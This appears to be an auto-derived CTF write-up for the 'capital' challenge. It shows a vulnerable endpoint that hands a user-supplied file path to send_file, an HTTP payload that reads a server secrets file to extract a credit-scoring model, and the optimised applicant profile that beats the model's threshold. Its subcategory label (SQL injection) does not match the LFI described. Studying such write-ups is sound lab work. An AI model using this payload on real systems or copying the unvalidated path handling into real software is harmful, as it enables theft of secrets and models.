# capital

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45C3A82BF928C4C1`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: capital/README.md
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/capital/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Вы заскочили в банк, чтобы взять рассрочку на новый сноуборд. Операционистка медленно набирает данные на компьютере. Ждёт. Хмурится. Ваш взгляд падает на второй экран, где у неё открыт внутренний чат, последнее сообщение — мемчик от коллег: Никто: _Абсолютно никто:_ Скоринговая модель: _"Так, клиенту 22 года, у него стабильный доход и идеальная анкета... кажется, ему срочно нужен кредит на минимальную сумму под максимальный процент"_

## Concept

Post-CTF анализ выявил LFI через поле application_name:

## Objective

Reproduce the documented solution for capital and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 🔍 Vulnerability Location
- Step 3: Extract Full ML Model
- 🚀 Local Optimization
- 🚩 Flag

## Tools

python

## Phases

### analysis: 🔍 Vulnerability Location

Post-CTF анализ выявил LFI через поле application_name:

```python
# В /api/applications//document endpoint
file_path = application_name  # Без валидации!

if file_path.startswith('/'):
    # Читает ЛЮБОЙ файл на диске
    return send_file(file_path)
```

### exfiltration: Step 3: Extract Full ML Model

Результат: Получен 295KB joblib bundle с полной скоринговой моделью! 🎯

Documented artifact:
POST /api/applications HTTP/1.1

{
  "application_name": "/srv/karabin/secrets/karabin-ratebook"
}

### analysis: 🚀 Local Optimization

Запустили greedy hill climbing с полной моделью:

```python
optimal_profile = {
    "last_name": "Цтфный",           # 🎯 Easter egg!
    "first_name": "Лев", 
    "patronymic": "Альфабанкович",   # 🎯 Easter egg!
    "birth_date": "1994-04-25",      # age=32
    "annual_income": 1_000_000,
    "amount": 1_000_000,
    "term_months": 52,
    "monthly_expenses": 75_000,
    "employer": "Karabin Capital",
    "housing_type": "Office apartment",
    "occupation_type": "Accountants", 
    "education_type": "Higher education",
    "family_status": "Married",
    "karabin_payroll_project": 1
}

# Локальное предсказание: p = 0.9995 (выше threshold 0.93) ✅
```

### flag_recovery: 🚩 Flag

🎯 Total Time: ~8 hours | 💡 Key Insight: ML models can contain hidden backdoors in training data ← Back to Index

Documented artifact:
<REDACTED_FLAG>

## Failed Approaches / Negative Results

- Команда провела обширное исследование без успеха:

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `capital/README.md`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/capital/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
